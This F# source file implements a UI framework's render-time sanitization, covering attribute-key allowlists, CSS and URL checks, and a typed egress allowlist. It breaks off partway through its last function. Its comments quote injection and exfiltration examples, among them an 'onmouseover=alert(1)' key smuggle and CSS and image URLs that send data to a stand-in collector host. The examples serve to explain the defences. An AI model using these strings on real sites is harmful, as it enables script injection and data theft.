module Fuaran.UI.Renderer.Sanitize

// ============================================================================
//  Fuaran — render-time sanitization contract.
//
//  The Author API (`Node.withExtraAttribute`) gates with the same key rule
//  (`Fuaran.UI.ExtraAttributeKey`), but the typed-tree's record-with
//  syntax (`{ node with ExtraAttributes = Some ... }`) bypasses that gate.
//  Wire decode is similarly best-effort — a malformed AI
//  emission that constructs ExtraAttributes through the JSON decoder OR a
//  malicious adapter that hand-builds a Node<'Msg> can still smuggle keys
//  into the renderer.
//
//  This module is the render-time enforcement floor. Every string the
//  renderer pours into a DOM attribute, URL prop, or raw-HTML sink first
//  passes through one of these functions — so the tree-emission layer is
//  no longer the only gate. The functions are pure, Fable-portable, and
//  testable in isolation (the XSS-payload corpus lives
//  in `Fuaran.UI.Tests/SanitizeTests.fs`).
//
//  Threat model summary (see `fuaran-dotnet/SANITIZATION.md` for the full doc):
//    1. ExtraAttributes — the KEY passes a positive character allowlist
//       (`[A-Za-z0-9-]` only) on top of the data-*/aria-* prefix rule, so
//       `on*` handlers, `style`, and any key carrying `=`, quote chars,
//       `<`, `>`, `/`, whitespace or control bytes are dropped; the
//       surviving key is emitted TRIMMED. The VALUE rejects C0 control
//       bytes (except tab) and `<` / `>`; quote characters are NOT
//       rejected in a value — both renderers escape attribute values
//       (React's encoder client-side, Feliz.ViewEngine's `Interop.mkAttr`
//       server-side), and that escaping is what makes a quote in a value
//       inert. Attribute NAMES are escaped by neither, which is why the
//       key gate is an allowlist rather than a denylist and why the SSR
//       emission site re-checks it (`isSafeAttributeName`).
//    2. URL props — block `javascript:`, `vbscript:`, raw `data:` schemes.
//       Allow http/https/mailto/tel + same-origin relative paths.
//    3. Markdown raw-HTML output — strip `<script>` / `<iframe>` / `<object>`
//       elements + `on*=` attributes + `javascript:` hrefs before the HTML
//       reaches `dangerouslySetInnerHTML`. Since Phase 292 the markdown HTML
//       comes from Fuaran's own deterministic GFM renderer (`Markdown.toHtml`),
//       which escapes by construction and never passes raw HTML through, so
//       this sweep is now defence-in-depth over a much smaller surface (it was
//       the primary gate when the source was the npm `marked` library).
//
//  The `NodeKind.Custom` runtime renderer is a HOST trust boundary, not
//  an AI-emission surface — see `fuaran-dotnet/SANITIZATION.md` "Custom-renderer
//  trust boundary". The host's `RegisterCustomRenderer` closure is
//  expected to do its own escaping; this module does not police it.
// ============================================================================

open System

// Every public entry here `isNull`-tests a `string` parameter as its first act —
// the defence-in-depth floor documented above, since a hand-built or
// wire-decoded record can carry a null the type says cannot exist. F# 10's
// nullness checker rejects that test on a non-nullable `string` (FS3261). This
// project already declares the posture project-wide via `<Nullable>disable</Nullable>`,
// but that property is the ENTRY project's under Fable — a nullable-enabled entry
// (e.g. Fuaran.UI.ServerDriven) transpiles these sources with nullness ON and the
// file stops compiling. The file-scoped suppression makes the posture travel with
// the source, per the obj-erasure `#nowarn` precedents in Fuaran.UI/Types.fs +
// Fuaran.fs. Do NOT drop the `isNull` guards — they are the contract.
#nowarn "3261"

// ─── ExtraAttributes key/value sanitization ────────────────────────────────

/// Positive character allowlist for an HTML attribute NAME: ASCII letters,
/// digits, and `-`. Everything else — `=`, `"`, `'`, `` ` ``, `<`, `>`, `/`,
/// space, tab, newline, C0 controls, and any non-ASCII byte — is rejected.
///
/// This is a REJECTION gate, not an escape, because HTML has no escape for an
/// illegal character in an attribute name: a space inside a name simply starts
/// a NEW attribute, and an `=` starts its value. So
/// `data-x=1 onmouseover=alert(1) z` is not a mangled attribute name, it is
/// three attributes, one of them a live event handler. Neither renderer escapes
/// the name (React's attribute encoder and Feliz.ViewEngine's `Interop.mkAttr`
/// both escape only the VALUE), so dropping the entry is the only sound
/// response.
///
/// Exported so the emission sites that write a name verbatim can re-check it as
/// defence in depth rather than trusting upstream validation alone.
///
/// Phase 2042: the rule is `Fuaran.UI.ExtraAttributeKey.isSafeName`, the one
/// definition the smart constructor and the build-time check read too.
let isSafeAttributeName (name: string) : bool =
    Fuaran.UI.ExtraAttributeKey.isSafeName name

/// Allowlist predicate for an ExtraAttributes key. The data-* / aria-* prefix
/// rule the smart-ctor enforces, plus explicit rejects for `on*` handlers and
/// `style`, plus `isSafeAttributeName` over the whole trimmed key — without
/// that last check a key like `data-x=1 onmouseover=alert(1) z` satisfies the
/// `data-` prefix and smuggles a live event handler into server-rendered HTML.
///
/// Note the predicate answers "is this key admissible", judged on its TRIMMED
/// form; `sanitizeExtraAttributes` is what emits the trimmed key, so a caller
/// using this predicate directly must trim before emission too.
///
/// Phase 2042: the rule is `Fuaran.UI.ExtraAttributeKey.isAllowed`. This floor
/// used to hold the only copy that checked the key's characters, so the smart
/// constructor and the build-time check admitted keys it then dropped.
let isAllowedExtraAttributeKey (key: string) : bool =
    Fuaran.UI.ExtraAttributeKey.isAllowed key

/// Reject values containing C0 control / NUL bytes (tab excepted) or angle
/// brackets. Quote characters are deliberately NOT rejected here: both
/// renderers escape attribute VALUES (React's attribute encoder client-side,
/// Feliz.ViewEngine's `Interop.mkAttr` server-side), so a quote in a value is
/// inert. This check is the defence-in-depth floor UNDER that escaping, not a
/// replacement for it — do not drop the escaping on the strength of this
/// predicate.
let isSafeExtraAttributeValue (value: string) : bool =
    if isNull value then
        false
    else
        let mutable ok = true

        for ch in value do
            // C0 control chars (including NUL, line breaks) — attribute
            // injection vector.
            if int ch < 0x20 && ch <> '\t' then
                ok <- false
            elif ch = '<' || ch = '>' then
                ok <- false

        ok

/// Filter a candidate ExtraAttributes map down to the entries that pass
/// both predicates, re-keyed on the TRIMMED key. Used at render time so the
/// renderer never trusts a hand-built ExtraAttributes map.
///
/// The re-key is load-bearing: the predicate judges `key.Trim()`, so emitting
/// the original would emit a string the gate never inspected — leading/trailing
/// whitespace around an otherwise-valid name is exactly the residue an
/// emission site would write verbatim. Two keys differing only in surrounding
/// whitespace collapse to one entry (last wins in the map's ordinal key order);
/// that is a deliberate, deterministic normalisation, not an accident.
let sanitizeExtraAttributes (attrs: Map<string, string>) : Map<string, string> =
    attrs
    |> Map.fold
        (fun acc k v ->
            if isAllowedExtraAttributeKey k && isSafeExtraAttributeValue v then
                Map.add (k.Trim()) v acc
            else
                acc)
        Map.empty

// ─── CSS-value sanitization (Phase 1523) ───────────────────────────────────
//
//  The renderer-side re-export of `Fuaran.UI.EmissionGrammar`'s CSS grammar,
//  on exactly the terms the URL floor below is re-exported: the RULE lives in
//  `Fuaran.UI` so `PreEmitValidate` can name a refusal before any renderer
//  runs, and the NAME lives here so an emission site adopts it by replacing one
//  call.
//
//  What the finding was. `BoxLayout.Grid.templateColumns` decodes as a free
//  string, and four server renderers concatenated it into
//  `style="grid-template-columns:…"` with no rule at all — so
//  `"1fr;background:url(https://collector/?d=…)"` closed the declaration, opened
//  a second one, and fetched on RENDER, with no user act, outside the egress
//  policy that governs every `href` and `src` in the same document. The React
//  client assigned a style OBJECT, where the browser drops the invalid value
//  silently. So the same tree was an exfiltration channel on four hosts and
//  inert on the fifth, which is precisely the disagreement the wire format
//  exists to rule out.

/// `true` when this string is safe to concatenate into a CSS declaration.
/// See `Fuaran.UI.EmissionGrammar.isSafeCssValue` for the rule and for what it
/// deliberately does NOT promise.
let isSafeCssValue (value: string) : bool =
    Fuaran.UI.EmissionGrammar.isSafeCssValue value

/// The CSS value to emit: the value when it passes, the empty string when it
/// does not. The one-call seam a style-emitting site adopts.
let sanitizeCssValue (value: string) : string =
    Fuaran.UI.EmissionGrammar.sanitizeCssValue value

/// The attribute an emission site attaches beside a refused CSS value, so the
/// refusal is visible in the DOCUMENT rather than only in a log — the same
/// posture `egressRefusalAttribute` keeps below.
[<Literal>]
let cssRefusalAttribute = Fuaran.UI.EmissionGrammar.cssRefusalAttribute

/// The CSS value to emit plus the refusal attributes to splice, given the SLOT
/// name the value came from. The slot name — never the value — is what the
/// marker carries, because a refused value is the payload.
let sanitizeCssValueForSlot (slot: string) (value: string) : string * (string * string) list =
    if isSafeCssValue value then
        (if isNull value then "" else value), []
    else
        Fuaran.UI.EmissionGrammar.cssRefusalValue, [ cssRefusalAttribute, slot ]

/// Defence-in-depth render-time sanitizer for `Box.ThemeScope` (Phase 3179, D80).
/// Keeps only sorted entries whose key matches `^--fuaran-[a-z0-9-]+$` and whose
/// value is non-empty and passes `isSafeStyleContentValue`; any rejected entry
/// emits one `[ cssRefusalAttribute, "themeScope" ]` refusal attribute.
let sanitizeThemeScope (scope: Map<string, string> option) : (string * string) list * (string * string) list =
    match scope with
    | None -> [], []
    | Some m when Map.isEmpty m -> [], []
    | Some m ->
        let mutable refused = false
        let kept = ResizeArray<string * string>()

        for k, v in m |> Map.toList |> List.sortBy fst do
            if
                Fuaran.UI.EmissionGrammar.isFuaranCustomPropertyName k
                && Fuaran.UI.EmissionGrammar.isSafeThemeScopeValue v
            then
                kept.Add(k, v)
            else
                refused <- true

        let attrs =
            if refused then
                [ cssRefusalAttribute, "themeScope" ]
            else
                []

        Seq.toList kept, attrs

/// Is this value safe to write into raw `<style>` element CONTENT? The shared
/// CSS grammar (`isSafeCssValue`) plus a refused `<` and `>`, and a refused
/// null: a `<style>` element's content is not escaped, and the HTML parser ends
/// the element at the first `</style` before any CSS parser sees the text.
///
/// Re-exported: the rule is defined ONCE, in `Fuaran.UI.EmissionGrammar`, so a
/// stylesheet producer that takes no renderer dependency reads the same
/// definition (Phase 3091). The strict-CSP collector (`Csp.isCollectableValue`)
/// reads it here; the theme stylesheet (`Theme.toCss`) reads it through
/// `EmissionGrammar.isSafeStylesheetValue`, which adds a refused `/*`.
let isSafeStyleContentValue (value: string) : bool =
    Fuaran.UI.EmissionGrammar.isSafeStyleContentValue value

/// The SVG paint (`fill` / `stroke`) to emit: the value when it is a colour in
/// the closed grammar, `"none"` when it is not.
///
/// A paint slot needs a POSITIVE grammar where a generic CSS value does not,
/// and the reason is the whole of the finding: `url(https://collector/x)`
/// contains no forbidden character, so it passes `isSafeCssValue` — and in an
/// SVG `fill` it names a paint server, which the user agent fetches. Only
/// naming what a colour may BE excludes it.
let sanitizePaintValue (value: string) : string =
    Fuaran.UI.EmissionGrammar.sanitizePaintValue value

// ─── Anchor token slots — `target` / `rel` (Phase 1523) ────────────────────
//
//  Re-exported for the same reason and on the same terms. `Link.rel` and
//  `Link.target` are free strings on the wire and were emitted VERBATIM by
//  every renderer, so `rel="opener"` on a `_blank` link re-enabled
//  `window.opener` — handing the opened document a live reference to the
//  opening one — and `target` could name an arbitrary browsing context.
//
//  The narrowing of the WIRE is a §4b amendment PROPOSAL
//  (`docs/proposals/link-target-rel-narrowing.md`); no decoder narrows in this
//  change-set. What every renderer does now is emit only what these return.

/// The `target` to emit, or `None` to omit the attribute.
let sanitizeLinkTarget (target: string) : string option =
    Fuaran.UI.EmissionGrammar.sanitizeLinkTarget target

/// The `rel` attribute value to emit, or `None` to omit it — the declared
/// tokens filtered to the closed set, plus `noopener noreferrer` forced when
/// the sanitised target is `_blank`.
let sanitizeLinkRelAttribute (rel: string option) (sanitizedTarget: string option) : string option =
    Fuaran.UI.EmissionGrammar.sanitizeLinkRelAttribute rel sanitizedTarget

/// The two anchor attributes a link emits, resolved together: the declared
/// `target` and `rel` in, the pair to emit out. One call, because the `rel`
/// rule DEPENDS on the sanitised target (the forced `noopener noreferrer`), so
/// a site that sanitised them independently would get the dependency wrong in
/// exactly the case that matters.
let sanitizeLinkAnchor (target: string option) (rel: string option) : string option * string option =
    let safeTarget =
        match target with
        | None -> None
        | Some t -> sanitizeLinkTarget t

    safeTarget, sanitizeLinkRelAttribute rel safeTarget

// ─── URL-scheme sanitization ───────────────────────────────────────────────
//
//  Phase 1523 — the RULE moved to `Fuaran.UI.EmissionGrammar`, beside
//  `WireLimits`, and this section is now the renderer-side re-export of it.
//
//  Why it moved rather than being duplicated: applied only here, the floor was
//  a RENDER-time rule, so it ran after decode, after `validate`, after the
//  op-stream persisted the tree and after the AI-tools surface introspected it.
//  A `javascript:` href therefore decoded clean, validated clean, persisted and
//  introspected as written, and was refused silently at render — so a model was
//  never told, the demand loop counted nothing, and a HEADLESS consumer (one
//  that decodes and persists without ever constructing a renderer) met no floor
//  at all. In `Fuaran.UI` the same rule is reachable by `PreEmitValidate`, which
//  names the refusal before any renderer runs.
//
//  Why the names stay HERE: every emission site in three renderer projects
//  calls `Sanitize.sanitizeUrl` / `sanitizeUrlOrBlank`, and every one of those
//  call sites is a place the floor is already correct. Re-exporting keeps the
//  move a one-file change with zero call-site churn, which is what makes it
//  safe to make — a 40-call-site rename would have been the risky half of an
//  otherwise mechanical move.

//  The two scheme SETS are not re-exported under private names here: nothing in
//  this file consults them any more (the decision they fed is
//  `Fuaran.UI.EmissionGrammar.sanitizeUrl`), and a private binding kept only to mirror a
//  name is a second place the set could appear to be edited. They are public on
//  `EmissionGrammar` for a host that wants to read what the floor admits.

/// §19 rule 1 — the WHATWG URL Standard's own pre-parse normalisation. See
/// `Fuaran.UI.EmissionGrammar.normalizeUrlForFloor` for why it is not `String.Trim()`.
let private normalizeUrlForFloor (s: string) : string =
    Fuaran.UI.EmissionGrammar.normalizeUrlForFloor s

/// Split a URL into `(schemeOpt, rest)`. See `Fuaran.UI.EmissionGrammar.extractScheme`.
let private extractScheme (url: string) : string option * string =
    Fuaran.UI.EmissionGrammar.extractScheme url

/// Returns the sanitized URL or `None` if the URL's scheme is rejected.
/// `data:` is rejected by default for href/src (image data: URLs are a known
/// XSS vector when fed into SVG); callers that need data: URLs must use the
/// `Trust.raw` opt-in seam (not in this commit's surface).
///
/// The DECISION lives in `Fuaran.UI.EmissionGrammar.sanitizeUrl`; this is the renderer's
/// name for it. The two cannot disagree, which is the point of the move.
let sanitizeUrl (url: string) : string option =
    Fuaran.UI.EmissionGrammar.sanitizeUrl url

/// Convenience: returns the URL itself if accepted, or the literal string
/// `"about:blank"` if rejected. Used by renderer call sites that have to
/// emit *some* href to keep the link element valid.
let sanitizeUrlOrBlank (url: string) : string =
    sanitizeUrl url |> Option.defaultValue "about:blank"

// ─── Destination policy — typed egress allowlists ──────────────────────────
//
//  Everything above answers "is this URL SAFE TO HAVE". Nothing above answers
//  "is this DESTINATION one the composition declared", and only the second
//  question closes exfiltration. `https://collector.example/?s=<bound state>`
//  passes every check in this file: the scheme is allowlisted, the host is
//  well-formed, there is no script anywhere in it. Put it in an `Image.src`
//  and the browser contacts it with NO user act at all — rendering IS the
//  request — carrying whatever the tree interpolated into the query string.
//
//  So the floor gains a second, orthogonal gate: a scheme allowlist says what
//  a URL may BE, and an origin allowlist says where it may GO. Both are
//  positive lists; neither substitutes for the other, and this one runs after
//  the other because there is no point asking where an unsafe URL points.
//
//  Two shapes are deliberate and worth stating, because both look like
//  omissions:
//
//    - A rule names a HOST, never a scheme and never a path. Scheme is already
//      reduced to the allowlisted set above, and every "scheme wildcard"
//      spelling anyone reaches for (`*://`, `http*://`, `https?://`) parses
//      differently on different hosts — which makes the wildcard itself the
//      vulnerability. Path scoping is likewise refused: a path is not a
//      security boundary, and a policy that appears to bound one invites
//      reliance on a bound it does not have.
//    - The policy is HOST-CONSTRUCTED and ENCODE-ONLY. There is a canonical
//      projection (`encodeEgressPolicy`) so a composition can publish its
//      declared egress for review and diff, and there is deliberately NO
//      decoder — see that function's note. A policy a tree could supply is a
//      policy a hostile tree can widen, which is not a policy.

/// The classes of destination a rule can be scoped to. Closed by construction:
/// a policy can say something only about a class this DU can name.
[<RequireQualifiedAccess>]
type EgressClass =
    /// A rendered `href` the user must ACT on — a link, a markdown anchor.
    | Hyperlink
    /// A rendered `src` the browser fetches with NO user act: an image, a
    /// stylesheet, a media element. THE exfiltration class — a destination
    /// here is contacted merely by rendering the tree, which is why it is
    /// scoped separately from `Hyperlink` rather than folded in with it.
    | Media
    /// A third-party DOCUMENT the browser fetches with no user act and then
    /// EXECUTES in its own browsing context (Phase 1111 — `NodeKind.Embed`).
    ///
    /// Scoped separately from `Media` rather than folded into it, and the
    /// separation is the whole of the phase's egress design. `Media` is
    /// fetch-and-display: the bytes are decoded by the user agent's own codec
    /// and reach no scripting context. An embed is fetch-and-EXECUTE: the bytes
    /// are a document that runs, makes its own requests, and can be granted
    /// script and its own origin. A composition that declared a CDN for image
    /// egress has said nothing about which documents it will run, and a class
    /// that conflated the two would let the first declaration answer the second
    /// question.
    | Embed
    /// A navigation the tree asks for (`Action.Navigate`, `PushState`).
    | Route
    /// A file download the tree asks for.
    | Download
    /// A file READ the tree asks for. It carries no URL of its own — see
    /// the note on the effect seam's classification — but it is scoped here
    /// so a policy can speak about it in the same vocabulary.
    | FileRead
    /// An API CALL the tree asks for (`Action.Call`) — Phase 1523.
    ///
    /// Scoped separately from every class above, and the separation is the
    /// point rather than a taxonomy preference. `Media` is fetch-and-display
    /// and `Embed` is fetch-and-execute; a `Call` is fetch-and-INGEST — the
    /// response is decoded and, with `into: State k`, written into the store
    /// the rest of the tree reads from and renders. So a `Call` is the only
    /// class that is simultaneously an EXFILTRATION channel (the endpoint is a
    /// tree-declared URL, and one click sends the browser to it with the user's
    /// ambient credentials) and an INJECTION channel (whatever answers becomes
    /// tree-visible data).
    ///
    /// A composition that declared a CDN for image egress has said nothing
    /// about which APIs it will call and ingest, which is exactly why folding
    /// this into `Media` would let the first declaration answer the second
    /// question — the same argument `Embed` makes against `Media`, one step
    /// further along.
    | Call

module EgressClass =

    /// Stable lowercase name — the wire spelling, and what a refusal records.
    let name (cls: EgressClass) : string =
        match cls with
        | EgressClass.Hyperlink -> "hyperlink"
        | EgressClass.Media -> "media"
        | EgressClass.Embed -> "embed"
        | EgressClass.Route -> "route"
        | EgressClass.Download -> "download"
        | EgressClass.FileRead -> "fileRead"
        | EgressClass.Call -> "call"

    /// Every class, in wire order. Used by `allowOrigin` when a rule is
    /// declared without a class scope (which means "every class").
    let all: EgressClass list =
        [ EgressClass.Hyperlink
          EgressClass.Media
          EgressClass.Embed
          EgressClass.Route
          EgressClass.Download
          EgressClass.FileRead
          EgressClass.Call ]

    /// Parse a wire spelling. Case-insensitive on the caller's behalf; an
    /// unknown name is `None` rather than a silently-ignored rule, because a
    /// policy that quietly drops a class it did not understand is broader than
    /// the one its author wrote.
    let parse (s: string) : EgressClass option =
        if isNull s then
            None
        else
            let k = s.Trim().ToLowerInvariant()
            all |> List.tryFind (fun c -> (name c).ToLowerInvariant() = k)

/// One allowed destination. Hosts only — no scheme, no port, no path.
type EgressOrigin =
    /// Exactly this host. `example.com` matches `example.com` and nothing
    /// else — not `a.example.com`, not `notexample.com`.
    | ExactHost of host: string
    /// This host and any subdomain of it. `example.com` matches
    /// `example.com` and `a.b.example.com`; it never matches
    /// `notexample.com`, because the match requires a label boundary. This is
    /// the "registrable suffix" spelling — a suffix, not a substring, and not
    /// a wildcard.
    | HostSuffix of suffix: string

/// One rule: an origin, and the classes it is declared FOR.
type EgressRule =
    {
        Origin: EgressOrigin
        /// The classes this origin is allowed for. An EMPTY list allows no
        /// class — a rule that names nothing permits nothing, which is the
        /// only reading consistent with a positive list. Use
        /// `EgressClass.all` to mean "every class".
        Classes: EgressClass list
    }

/// A typed egress allowlist.
type EgressPolicy =
    {
        Rules: EgressRule list
        /// When `true`, EVERY network origin is permitted and `Rules` is not
        /// consulted at all.
        ///
        /// This is the escape hatch, and it is a FIELD rather than the absence
        /// of rules on purpose: an empty allowlist must read as "nothing is
        /// declared", never as "everything is fine". Those are opposite
        /// postures and the empty list is what a half-built policy looks like,
        /// so conflating them would make the failure mode of forgetting to
        /// declare anything indistinguishable from deciding not to. It is
        /// `false` in `denyNonLocalEgress` and `true` only in
        /// `permissiveEgress`, which is named so reaching it is greppable.
        AllowAnyOrigin: bool
        /// Whether SAME-ORIGIN destinations (a relative path, a fragment, an
        /// empty URL) are permitted. `true` in both shipped policies: a tree
        /// pointing at its own host has not left, and denying it would make
        /// ordinary in-app links unrenderable. A host serving several tenants
        /// from one origin sets this `false` and declares what it means.
        AllowLocal: bool
        /// Whether destinations with no network host (`mailto:`, `tel:`) are
        /// permitted. `false` by default: `mailto:` IS an egress channel — a
        /// body parameter carries arbitrary text off the machine — and it has
        /// no host for a rule to name, so it cannot be allowlisted, only
        /// permitted wholesale.
        AllowNonNetwork: bool
    }

/// What a URL resolves to, once the scheme floor has accepted it.
[<RequireQualifiedAccess>]
type Destination =
    /// Same-origin: a relative path, a fragment, an empty URL.
    | Local
    /// An absolute network destination at this host — lowercased, with
    /// userinfo, port and any trailing dot removed.
    | Remote of host: string
    /// A scheme with no network host for a rule to name (`mailto:`, `tel:`).
    | NonNetwork of scheme: string
    /// The scheme floor rejected the URL, or it declares a network scheme with
    /// no extractable host.
    | Rejected

/// Why a destination was refused, or that it was not.
[<RequireQualifiedAccess>]
type EgressVerdict =
    /// Accepted. Carries the NORMALISED URL to emit — the same string
    /// `sanitizeUrl` would have returned, so an accepting call site needs no
    /// second pass.
    | Allowed of url: string
    /// `sanitizeUrl` rejected it before policy was ever consulted.
    | UnsafeUrl
    /// A network destination whose host this policy does not declare for this
    /// class. Carries the HOST ONLY — never the path or query, which is
    /// exactly where an exfiltrated payload would be sitting.
    | UndeclaredOrigin of host: string * cls: EgressClass
    /// A same-origin destination under a policy that denies local egress.
    | LocalDenied of cls: EgressClass
    /// A hostless scheme under a policy that denies non-network egress.
    | NonNetworkDenied of scheme: string * cls: EgressClass

/// Network schemes — the ones that reach a host a rule can name. A scheme the
/// floor allows but that is absent here (`mailto`, `tel`) is `NonNetwork`.
let private networkSchemes = Set.ofList [ "http"; "https"; "ftp"; "sftp" ]

/// Lowercase, trim, and drop a single trailing root dot (`example.com.` and
/// `example.com` are the same host to a resolver, so they must be the same
/// host to a policy — otherwise the dotted spelling walks straight past an
/// exact rule).
let private normalizeHost (h: string) : string =
    if isNull h then
        ""
    else
        let t = h.Trim().ToLowerInvariant()

        if t.EndsWith(".", StringComparison.Ordinal) then
            t.Substring(0, t.Length - 1)
        else
            t

/// Extract the host from an absolute URL's authority, WHATWG-style: `\` counts
/// as `/` when locating the authority, userinfo before the LAST `@` is
/// discarded, a port is dropped, and an IPv6 literal keeps its brackets.
///
/// The `LastIndexOf '@'` is load-bearing rather than fussy: `https://good.example@evil.example/x`
/// is a request to `evil.example`, and a naive first-`@` split reads it as the
/// opposite — which is the classic credential-confusion spelling an allowlist
/// exists to refuse.
let private authorityHost (url: string) : string option =
    let colon = url.IndexOf ':'

    if colon < 0 then
        None
    else
        let mutable i = colon + 1
        let mutable slashes = 0

        while i < url.Length && (url[i] = '/' || url[i] = '\\') do
            slashes <- slashes + 1
            i <- i + 1

        if slashes < 2 then
            None
        else
            let start = i
            let mutable j = i

            let isAuthorityEnd (c: char) =
                c = '/' || c = '\\' || c = '?' || c = '#'

            while j < url.Length && not (isAuthorityEnd url[j]) do
                j <- j + 1

            let authority = url.Substring(start, j - start)

            let afterUserInfo =
                let at = authority.LastIndexOf '@'

                if at >= 0 then authority.Substring(at + 1) else authority

            if afterUserInfo = "" then
                None
            elif afterUserInfo.StartsWith("[", StringComparison.Ordinal) then
                let close = afterUserInfo.IndexOf ']'

                if close < 0 then
                    None
                else
                    Some(afterUserInfo.Substring(0, close + 1).ToLowerInvariant())
            else
                let port = afterUserInfo.IndexOf ':'

                let h =
                    if port >= 0 then
                        afterUserInfo.Substring(0, port)
                    else
                        afterUserInfo

                let n = normalizeHost h
                if n = "" then None else Some n

/// Resolve a URL to the destination a policy reasons about. Runs the scheme
/// floor FIRST — there is nothing to say about where an unsafe URL points.
let classifyDestination (url: string) : Destination =
    match sanitizeUrl url with
    | None -> Destination.Rejected
    | Some safe ->
        if safe = "" then
            Destination.Local
        else
            match extractScheme safe with
            // No scheme reaching here is same-origin: `sanitizeUrl` has
            // already refused every protocol-relative spelling, which is the
            // one schemeless shape that leaves the origin.
            | None, _ -> Destination.Local
            | Some scheme, _ when networkSchemes.Contains scheme ->
                match authorityHost safe with
                | Some h -> Destination.Remote h
                | None -> Destination.Rejected
            | Some scheme, _ -> Destination.NonNetwork scheme

/// Does this rule's origin match this host?
let private originMatches (origin: EgressOrigin) (host: string) : bool =
    match origin with
    | ExactHost h ->
        let h = normalizeHost h
        h <> "" && h = host
    | HostSuffix s ->
        let s = normalizeHost s
        s <> "" && (host = s || host.EndsWith("." + s, StringComparison.Ordinal))

/// Is this host declared for this class by this policy?
let isDeclaredOrigin (policy: EgressPolicy) (cls: EgressClass) (host: string) : bool =
    let host = normalizeHost host

    host <> ""
    && (policy.AllowAnyOrigin
        || policy.Rules
           |> List.exists (fun r -> List.contains cls r.Classes && originMatches r.Origin host))

/// The whole check: scheme floor, then destination policy, for one class.
let checkDestination (policy: EgressPolicy) (cls: EgressClass) (url: string) : EgressVerdict =
    match classifyDestination url with
    | Destination.Rejected -> EgressVerdict.UnsafeUrl
    | Destination.Local ->
        if policy.AllowLocal then
            EgressVerdict.Allowed(sanitizeUrl url |> Option.defaultValue "")
        else
            EgressVerdict.LocalDenied cls
    | Destination.NonNetwork scheme ->
        if policy.AllowNonNetwork then
            EgressVerdict.Allowed(sanitizeUrl url |> Option.defaultValue "")
        else
            EgressVerdict.NonNetworkDenied(scheme, cls)
    | Destination.Remote host ->
        if isDeclaredOrigin policy cls host then
            EgressVerdict.Allowed(sanitizeUrl url |> Option.defaultValue "")
        else
            EgressVerdict.UndeclaredOrigin(host, cls)

/// Log-safe description of a verdict. Carries the HOST and the CLASS, never
/// the URL — the same discipline the effect seam's denial record keeps, and for
/// the same reason: a refusal record outlives the session, and the query string
/// of a refused exfiltration attempt is the payload itself.
let describeEgressVerdict (v: EgressVerdict) : string =
    match v with
    | EgressVerdict.Allowed _ -> "destination allowed"
    | EgressVerdict.UnsafeUrl -> "destination refused: the URL is not safe to render"
    | EgressVerdict.UndeclaredOrigin(host, cls) ->
        sprintf "destination refused: origin '%s' is not declared for '%s' egress" host (EgressClass.name cls)
    | EgressVerdict.LocalDenied cls ->
        sprintf "destination refused: this policy denies same-origin '%s' egress" (EgressClass.name cls)
    | EgressVerdict.NonNetworkDenied(scheme, cls) ->
        sprintf
            "destination refused: scheme '%s' has no origin to declare for '%s' egress"
            scheme
            (EgressClass.name cls)

/// The `href` / `src` a REFUSED destination renders as.
///
/// Deliberately NOT the bare `about:blank` that `sanitizeUrlOrBlank` emits: a
/// silent neuter is indistinguishable from an authoring mistake, and the whole
/// point of the 782 posture is that "nothing happened" and "this was refused"
/// are different facts. The fragment is inert in every browser and greppable in
/// a rendered document.
[<Literal>]
let egressRefusalUrl = "about:blank#fuaran-egress-refused"

/// The attribute name an emission site attaches beside a refused destination.
/// Passes `isSafeAttributeName` and the `data-` prefix rule by construction, so
/// it survives `sanitizeExtraAttributes` unchanged.
[<Literal>]
let egressRefusalAttribute = "data-fuaran-egress-refused"

/// The refusal marker for a verdict, or `None` when the destination was
/// allowed. The VALUE names the class and — where there is one — the host; it
/// never carries the URL, for the reason `describeEgressVerdict` gives.
let egressRefusalMarker (v: EgressVerdict) : (string * string) option =
    match v with
    | EgressVerdict.Allowed _ -> None
    | EgressVerdict.UnsafeUrl -> Some(egressRefusalAttribute, "unsafe-url")
    | EgressVerdict.UndeclaredOrigin(host, cls) -> Some(egressRefusalAttribute, EgressClass.name cls + ":" + host)
    | EgressVerdict.LocalDenied cls -> Some(egressRefusalAttribute, EgressClass.name cls + ":local")
    | EgressVerdict.NonNetworkDenied(scheme, cls) -> Some(egressRefusalAttribute, EgressClass.name cls + ":" + scheme)

/// The one-call render seam: the URL to emit, plus the attributes that record a
/// refusal in the document itself. An emission site adopts this by replacing its
/// `sanitizeUrlOrBlank` call and splicing the returned attribute list — which is
/// the whole adoption, per call site.
let sanitizeUrlForEgress (policy: EgressPolicy) (cls: EgressClass) (url: string) : string * (string * string) list =
    let verdict = checkDestination policy cls url

    match verdict with
    | EgressVerdict.Allowed safe -> safe, []
    | refused ->
        egressRefusalUrl,
        (match egressRefusalMarker refused with
         | Some kv -> [ kv ]
         | None -> [])

/// The `embed` SCHEME floor (Phase 1111) — §19-class, and deliberately NOT §19.
///
/// `https` is the only accepted scheme. Everything else is refused, and the two
/// exclusions worth naming are the ones §19 accepts:
///
///   * `http` — an embed is fetched and then EXECUTED, so a document delivered
///     over a channel any intermediary can rewrite is an intermediary's script
///     running in a frame this page created.
///   * a SCHEMELESS (relative) reference — it names a same-origin document,
///     which is exactly the shape where `AllowSameOrigin` together with
///     `AllowScripts` lets the framed document reach its own frame element and
///     remove the sandbox attribute. A host that wants to compose its own
///     content has a kind for that; this kind is for the uncooperative third
///     party.
///
/// One accepted scheme and NO positional test, which is the second reason this
/// is its own function rather than a parameter on the §19 floor: rule 5's
/// protocol-relative check exists because a schemeless reference is otherwise
/// admitted, and a class that admits none cannot inherit that rule's evasion
/// surface. Rule 1's normalisation is still shared — it is what makes the
/// scheme extraction see the string the parser will see.
///
/// `None` means REFUSED, and the caller drops the attribute rather than
/// substituting anything: an `<iframe>` with no `src` is a well-defined empty
/// frame that fetches nothing, where a refusal URL in an embed's `src` would be
/// a frame that renders a page the author never named.
let sanitizeEmbedSrc (url: string) : string option =
    if isNull url then
        None
    else
        let normalized = normalizeUrlForFloor url

        if normalized = "" then
            None
        else
            match extractScheme normalized with
            | Some "https", _ -> Some normalized
            | _ -> None

/// The one-call embed render seam: the `src` to emit (or `None` to omit the
/// attribute), plus the attributes that record a refusal in the document.
///
/// Two gates in order, exactly as `sanitizeUrlForEgress` runs them: the scheme
/// floor above says what the URL may BE, then the destination policy says where
/// it may GO — under `EgressClass.Embed`, never `Media`.
let sanitizeEmbedSrcForEgress (policy: EgressPolicy) (url: string) : string option * (string * string) list =
    match sanitizeEmbedSrc url with
    | None -> None, [ egressRefusalAttribute, EgressClass.name EgressClass.Embed + ":unsafe-url" ]
    | Some safe ->
        match checkDestination policy EgressClass.Embed safe with
